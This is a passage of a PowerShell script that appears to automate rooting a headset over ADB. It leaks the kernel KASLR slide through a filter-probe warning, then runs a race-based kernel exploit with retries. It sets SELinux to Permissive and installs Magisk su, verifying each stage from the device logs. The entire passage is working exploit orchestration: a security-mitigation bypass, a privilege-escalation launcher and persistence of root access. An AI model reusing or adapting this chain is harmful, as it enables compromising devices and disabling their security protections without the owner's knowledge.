    if ((Get-Marked $markerOut 'MARKER_WRITTEN') -ne '1' -or $markerOut -notmatch ('(?m)^' + [regex]::Escape($markerLine) + '\s*$')) {
        throw "Could not write and read back the per-boot boot record $markerPath. Refusing to run the probe without it. Output: $markerOut"
    }
    $script:Touched = $true
    Write-Host "  Boot record written and read back: $markerLine"
    Complete-Phase 'record'

    # The race is sensitive to background load. Put the display to sleep
    # before spending the single per-boot probe. The boot record is already in
    # place, so a transient ADB failure here stops the run safely.
    $null = Confirm-DeviceAsleep 'before the probe'

    Start-Phase
    Write-Step 'Leaking the KASLR slide with one filter probe'
    $script:Touched = $true
    $probeCmd = @'
echo PROBE_START=$(date '+%m-%d %H:%M:%S')
cd /data/local/tmp || exit 1
timeout -k 2 30 ./wq7x_kprobe >cranberry_kaslr.log 2>&1
echo FILTERPROBE_RC=$?
echo ===KERNEL_TAIL===
logcat -b kernel -d -t 512
'@
    $probeOut = Sh $probeCmd
    $probeRc = Get-Marked $probeOut 'FILTERPROBE_RC'
    if ($probeRc -ne '0') {
        throw "The filter probe did not exit cleanly (FILTERPROBE_RC=$probeRc). Reboot the headset before retrying."
    }
    $probeStart = Get-Marked $probeOut 'PROBE_START'
    $tailText = ''
    if ($probeOut -match '(?s)===KERNEL_TAIL===\n(.*)$') { $tailText = $Matches[1] }
    $after = Get-FilterWarn $tailText
    if ($after.Blocks -lt 1 -or $null -eq $after.X28 -or -not $after.Stamp) {
        throw ("The single filter probe produced no fresh process_preds+0x6c8 WARN " +
            "(matching blocks in kernel tail=$($after.Blocks), $probeRc). " +
            'Tracefs may be disabled or the kernel log tail may have rolled; reboot, reconnect ADB and retry.')
    }
    if (-not $probeStart) {
        throw 'Could not read the probe start time from the device. Reboot the headset before retrying.'
    }
    if ($after.Stamp -lt $probeStart) {
        throw ("The newest helper WARN ($($after.Stamp)) predates this probe ($probeStart); " +
            'no fresh WARN was produced. Reboot the headset before retrying.')
    }
    $x28 = [uint64]$after.X28
    $profileStaticCtype = [uint64]$DeviceProfile.StaticCtype
    if ($x28 -le $profileStaticCtype) {
        throw "Fresh WARN x28 $(Hex $x28) is below static _ctype $(Hex $profileStaticCtype). Reboot before retrying."
    }
    $slide = [uint64]($x28 - $profileStaticCtype)
    if (($slide % $SlideAlign) -ne 0) {
        throw "The slide is not 2 MiB aligned: $(Hex $slide). Reboot before retrying."
    }
    if ($slide -eq 0 -or $slide -gt $MaxSlide) {
        throw "The slide is not plausible: $(Hex $slide). Reboot before retrying."
    }
    Write-Host "  fresh WARN at $($after.Stamp) blocks=$($after.Blocks) x28=$(Hex $x28) slide=$(Hex $slide)"
    Write-Host "  static _ctype=$(Hex $profileStaticCtype)"
    Complete-Phase 'probe'

    Start-Phase
    $logText = ''
    $payloadRc = $null
    for ($attempt = 1; $attempt -le $MaxExploitAttempts; $attempt++) {
        Write-Step ("Running the hardened exploit (attempt {0}/{1})" -f $attempt, $MaxExploitAttempts)
        if ($attempt -gt 1) {
            Start-Sleep -Milliseconds $ExploitRetryDelayMs
        }
        $null = Confirm-DeviceAsleep ("before exploit attempt {0}/{1}" -f $attempt, $MaxExploitAttempts)
        $exploitCmd = @'
cd /data/local/tmp || exit 1
rm -f cranberry_exploit.log
setsid sh -c './wq7x_run __ARGS__ >cranberry_exploit.log 2>&1; echo EXPLOIT_RC=$? >>cranberry_exploit.log' >/dev/null 2>&1 </dev/null &
echo EXPLOIT_STARTED=$!
# Leave the race window undisturbed. The earlier host flow slept 2 s before its
# first poll; polling on the device right away spawns processes that can
# preempt the timing-sensitive pinned workers and degrade the race hit rate.
sleep 2
timeout 900 sh -c 'while ! grep -q CRANBERRY_PAYLOAD_DONE cranberry_exploit.log 2>/dev/null && ! grep -q EXPLOIT_RC cranberry_exploit.log 2>/dev/null; do sleep 0.2; done'
cat cranberry_exploit.log
'@
        $exploitArgs = [string]$DeviceProfile.ExploitArgs
        if ($DeviceProfile.AppendSlide) {
            $exploitArgs = $exploitArgs + ' ' + ('{0:x}' -f $slide)
        }
        $exploitCmd = $exploitCmd.Replace('__ARGS__', $exploitArgs)
        $exploitOut = Sh $exploitCmd
        $logText = (($exploitOut -split "`n") | Where-Object { $_ -notmatch '^EXPLOIT_STARTED=' }) -join "`n"
        $payloadRc = $null
        if ($logText -match 'CRANBERRY_PAYLOAD_DONE rc=(\d+)') {
            $payloadRc = $Matches[1]
        }
        if ($null -eq $payloadRc) {
            if (-not (Test-CleanStage1Miss $logText $bootId)) {
                $lastLines = (($logText -split "`n") | Where-Object { $_ } | Select-Object -Last 12) -join "`n"
                throw ("Exploit attempt {0}/{1} did not complete and is not a clean stage-1 miss. Refusing to retry automatically; reboot the headset before retrying. Last device output:`n{2}" -f $attempt, $MaxExploitAttempts, $lastLines)
            }
            # Let the setsid wrapper finish exiting before checking for stragglers.
            Start-Sleep -Milliseconds 500
            Assert-CleanMissDeviceState $bootId $attempt
            if ($attempt -ge $MaxExploitAttempts) {
                throw ("All {0} exploit attempts on this boot ended in clean stage-1 misses. Reboot the headset before retrying." -f $MaxExploitAttempts)
            }
            Write-Host ("  Attempt {0}/{1} was a clean stage-1 miss (no stage-1 hit, SELinux still Enforcing); will retry on this boot." -f $attempt, $MaxExploitAttempts) -ForegroundColor Yellow
            continue
        }
        break
    }
    if ($null -eq $payloadRc) {
        throw 'The exploit finished without a payload result. Reboot before retrying.'
    }
    if ($payloadRc -ne '0') {
        throw "The Cranberry payload returned rc=$payloadRc. Reboot before retrying."
    }
    if ($logText -notmatch 'SESSION_RC=0') {
        throw 'The payload bridge finished without SESSION_RC=0. Reboot before retrying.'
    }
    if ($logText -notmatch 'STAGE1_LEAK' -or $logText -notmatch 'STAGE2_FINAL_ARMED') {
        throw 'The exploit log is missing stage-1/stage-2 markers. Reboot before retrying.'
    }
    if ($logText -notmatch ("(?m)^KASLR slide=" + [regex]::Escape((Hex $slide)) + ' ')) {
        throw "The exploit did not use the slide derived from the fresh WARN ($(Hex $slide)). Reboot before retrying."
    }
    if ($logText -notmatch 'CapEff:\s*000001ffffffffff') {
        throw 'The payload bridge did not report the full capability set (CapEff=000001ffffffffff).'
    }
    if ($logText -notmatch '(?m)^BRIDGE_ENFORCE_RAW=0$' -or $logText -notmatch '(?m)^BRIDGE_GETENFORCE_AFTER=Permissive$') {
        throw 'The payload bridge did not report SELinux permissive after the session.'
    }

    Write-Host ''
    Write-Host ("  exploit attempt {0}/{1} reached the payload" -f $attempt, $MaxExploitAttempts) -ForegroundColor Green
    Write-Host '--- exploit and payload proof (from device) ---'
    foreach ($line in ($logText -split "`n")) {
        if ($line -match '^(BOOT_ID|KASLR_LOGCAT|KASLR slide=|STAGE1_HIT|STAGE1_LEAK|STAGE2_PREP_HIT|STAGE2_FINAL_ARMED|STAGE2_FINAL_HIT|ROOT_RESULT|===== cranberry payload bridge =====|CRANBERRY_PAYLOAD_START|BRIDGE_PID=|uid=0\(root\)|CapEff:|BRIDGE_ENFORCE_RAW=|BRIDGE_GETENFORCE=|BRIDGE_CONTEXT=|SESSION_RC=|BRIDGE_ENFORCE_AFTER_RAW=|BRIDGE_GETENFORCE_AFTER=|CRANBERRY_PAYLOAD_DONE|EXPLOIT_RC=)') {
            Write-Host "  $line"
        }
    }
    Complete-Phase 'payload'

    Start-Phase
    Write-Step 'Verifying real root, Magisk su and the full manager'
    $stateCmd = @'
echo ===META_BEGIN===
echo BOOT_ID=$(cat /proc/sys/kernel/random/boot_id)
echo ENFORCE=$(getenforce)
echo ENFORCE_RAW=$(cat /sys/fs/selinux/enforce)
ls -l /system/bin/su /system/bin/magisk 2>/dev/null
echo ===META_END===
echo ===RESULT_BEGIN===
cat /data/local/tmp/rootbeer_result 2>/dev/null
echo ===RESULT_END===
echo ===PAYLOAD_RESULT_BEGIN===
cat /data/local/tmp/rootbeer_payload_result 2>/dev/null
echo ===PAYLOAD_RESULT_END===
echo ===SESSION_LOG_BEGIN===
cat /data/local/tmp/session.log 2>/dev/null
echo ===SESSION_LOG_END===
'@
    $stateOut = Sh $stateCmd
    $meta = Get-Between $stateOut '===META_BEGIN===' '===META_END==='

    $finalBoot = Get-Marked $meta 'BOOT_ID'
    if ($finalBoot -ne $bootId) { throw 'The headset rebooted during the run. Start again on the new boot.' }

    $enforce = Get-Marked $meta 'ENFORCE'
    $enforceRaw = Get-Marked $meta 'ENFORCE_RAW'
    if ($enforce -ne 'Permissive' -or $enforceRaw -ne '0') {
        throw "SELinux is not Permissive at the end: getenforce=$enforce raw=$enforceRaw"
    }

    if ($meta -notmatch '/system/bin/su' -or $meta -notmatch '/system/bin/magisk') {
        throw "/system/bin/su or /system/bin/magisk is missing:`n$meta"
    }
    $suPaths = (($meta -split "`n") | Where-Object { $_ -match '^-' } | Select-Object -First 2) -join "`n"

    $rootChecks = @'
echo ===SU_ID===
id
echo ===MAGISKD===
pidof magiskd
echo ===MAGISK_VER===
/debug_ramdisk/magisk64 -c 2>/dev/null
echo ===PM_PATH===
P=$(pm path com.horizonx.magisk | sed -n s/^package://p | head -n 1)
echo MGR_PATH=$P
echo ===DUMP===
dumpsys package com.horizonx.magisk
echo ===PKG_UID===
pm list packages -U com.horizonx.magisk
echo ===MGR_SHA===
sha256sum $P
'@
    $rootOut = Sh ("su -c '" + $rootChecks + "' 2>/dev/null")
    $suId = Get-MarkerSection $rootOut 'SU_ID'
    if ($suId -notmatch 'uid=0') { throw "su did not answer as uid 0: $suId" }
    if ($suId -notmatch 'context=u:r:magisk:s0') { throw "su answered uid 0 outside the Magisk domain: $suId" }

    $magiskd = Get-MarkerSection $rootOut 'MAGISKD'
    if (-not $magiskd) { throw 'su answered as uid 0 but magiskd is not running.' }
    $magiskVer = Get-MarkerSection $rootOut 'MAGISK_VER'
    if ($magiskVer -notmatch '1db2ceaf') { throw "Magisk version is not the expected HorizonX Magisk build: '$magiskVer'" }

    $mgrPath = Get-MarkerSection $rootOut 'PM_PATH'
    if ($mgrPath -match '^MGR_PATH=(.+)$') { $mgrPath = $Matches[1].Trim() } else { $mgrPath = '' }
    if (-not $mgrPath) { throw 'The Magisk manager package is not installed (pm path returned no package).' }

    $mgrDump = Get-MarkerSection $rootOut 'DUMP'
    $mgrVcode = 0
    $mgrVname = ''
    if ($mgrDump -match 'versionCode=(\d+)') { $mgrVcode = [int]$Matches[1] }
    if ($mgrDump -match 'versionName=([^\s]+)') { $mgrVname = $Matches[1] }
    if ($mgrVcode -lt 30700 -or $mgrVname -ne '1db2ceaf') {
        throw "The Magisk manager is not the full HorizonX Magisk build (versionCode=$mgrVcode versionName=$mgrVname)."
    }

    $pkgUidText = Get-MarkerSection $rootOut 'PKG_UID'
    if ($pkgUidText -notmatch 'uid:(\d+)') { throw "Could not read the Magisk manager app UID: '$pkgUidText'" }
    $appUid = $Matches[1]

    $mgrHashLine = Get-MarkerSection $rootOut 'MGR_SHA'
    if ($mgrHashLine -notmatch '^([0-9a-fA-F]{64})\s+') {
        throw "Could not hash the installed manager APK at $mgrPath : '$mgrHashLine'"
    }
    $mgrHash = $Matches[1].ToLowerInvariant()
    if ($mgrHash -ne $ApkSha256) {
        throw "The installed manager APK is not the full 6 MB HorizonX Magisk APK (sha256=$mgrHash, expected $ApkSha256; a stub is 82 KB)."
    }

    $appSu = ShSoft "timeout 20 su -c '/data/local/tmp/asuid $appUid /system/bin/su -c `"id -u`"' 2>/dev/null"
    if ($appSu.Trim() -ne '0') {
        throw "App-UID su failed for manager uid ${appUid}: '$appSu'"
    }

    $resultText = Get-Between $stateOut '===RESULT_BEGIN===' '===RESULT_END==='
    foreach ($needle in @('ROOTBEER_RESULT=1', 'payload_rc=0', 'enforce=0', 'root_backend=magisk',
                          'manager=com.horizonx.magisk', 'enforce_final=0')) {
        if ($resultText -notmatch ('(?m)^' + [regex]::Escape($needle) + '$')) {
            throw "rootbeer_result is missing '$needle':`n$resultText"
        }
    }
    $payloadResult = Get-Between $stateOut '===PAYLOAD_RESULT_BEGIN===' '===PAYLOAD_RESULT_END==='
    if ($payloadResult -notmatch '(?m)^sl_magisk_pm=(ok|up_to_date)') {
        throw "The payload did not install or validate the full manager:`n$payloadResult"
    }
    if ($payloadResult -notmatch '(?m)^sl_magisk=(ok|already_active)') {
        throw "The Magisk payload did not report success:`n$payloadResult"
    }
    $sessionLog = Get-Between $stateOut '===SESSION_LOG_BEGIN===' '===SESSION_LOG_END==='
    foreach ($needle in @('SESSION_DONE', 'app_uid_su=0', 'app_uid_su_rc=0', 'root_backend=magisk',
                          'debug_ramdisk_bridge=ok', 'debug_ramdisk_privacy=ok',
                          'zygote_socket=yes', 'zygote_app_su_mount_master=0',
                          'zygote_app_su_mount_master_rc=0', 'FINAL_ENFORCE=Permissive raw=0')) {
        if ($sessionLog -notmatch [regex]::Escape($needle)) {
            throw "session.log is missing '$needle'. Tail:`n" + (($sessionLog -split "`n" | Select-Object -Last 25) -join "`n")
        }
    }
    if ($sessionLog -match 'WARNING: Magisk manager package com\.horizonx\.magisk not found') {
        throw 'session.log still reports the Magisk manager package missing.'
    }

    Write-Host $suId
    Write-Host "  boot=$finalBoot (unchanged)"
    Write-Host "  magiskd=$magiskd version=$magiskVer"
    Write-Host "  selinux=$enforce raw=$enforceRaw"
    Write-Host "  /system/bin/su and /system/bin/magisk: $(($suPaths -split "`n" | Select-Object -First 1))"
    Write-Host "  manager=$mgrPath"
    Write-Host "  manager versionCode=$mgrVcode versionName=$mgrVname uid=$appUid sha256=$mgrHash"
    Write-Host "  app-UID su ($appUid): $($appSu.Trim())"
    Write-Host '  rootbeer_result: payload_rc=0 root_backend=magisk manager=com.horizonx.magisk enforce_final=0'
    Write-Host '  session.log: SESSION_DONE app_uid_su=0 app_uid_su_rc=0 debug_ramdisk_bridge=ok debug_ramdisk_privacy=ok zygote_socket=yes zygote_app_su_mount_master=0 zygote_app_su_mount_master_rc=0 FINAL_ENFORCE=Permissive raw=0'
    Complete-Phase 'verify'

    Start-Phase
    $logDir = Join-Path $env:TEMP ('cranberry-oneclick-' + (Get-Date -Format 'yyyyMMdd-HHmmss'))
    try {
        New-Item -ItemType Directory -Path $logDir -Force | Out-Null
        $remoteLogs = @('cranberry_exploit.log', 'cranberry_kaslr.log', 'session.log',
                        'rootbeer_result', 'rootbeer_payload_result', 'rootbeer_guard.log',
                        'rootbeer_daemon.log') | ForEach-Object { "$Tmp/$_" }
        Invoke-Adb -Arguments (@('pull') + $remoteLogs + @($logDir)) -AllowFailure | Out-Null
        Write-Host "  Logs copied to $logDir"
    } catch {
        Write-Host "  WARNING: could not copy logs locally: $($_.Exception.Message)" -ForegroundColor Yellow
    }
    Complete-Phase 'logs'

    $totalSec = $script:Total.Elapsed.TotalSeconds
    $parts = @()
    foreach ($key in $timings.Keys) { $parts += ("$key {0:N1}s" -f $timings[$key]) }
    $parts += ("total {0:N1}s" -f $totalSec)
    Write-Host ("  timing: " + ($parts -join ', '))

    Write-Host ''
    Write-Host 'SUCCESS: real uid=0, Magisk su, app-UID su and the full HorizonX Magisk manager (com.horizonx.magisk) are active; SELinux remains Permissive. No partition was written.' -ForegroundColor Green
    exit 0
} catch {
    Write-Host ''
    Write-Host "FAILED: $($_.Exception.Message)" -ForegroundColor Red
    if ($script:Touched) {
        try {
            $tail = ShSoft "tail -n 25 $Tmp/cranberry_exploit.log 2>/dev/null"
            if ($tail) {
                Write-Host '--- device exploit log tail ---'
                Write-Host $tail
            }
        } catch { }
        Write-Host 'This boot is recorded as having started a probe or exploit run. Reboot the headset before retrying.' -ForegroundColor Yellow
    } else {
        Write-Host 'No probe or exploit was run on the device.' -ForegroundColor Yellow
    }
    exit 1
}
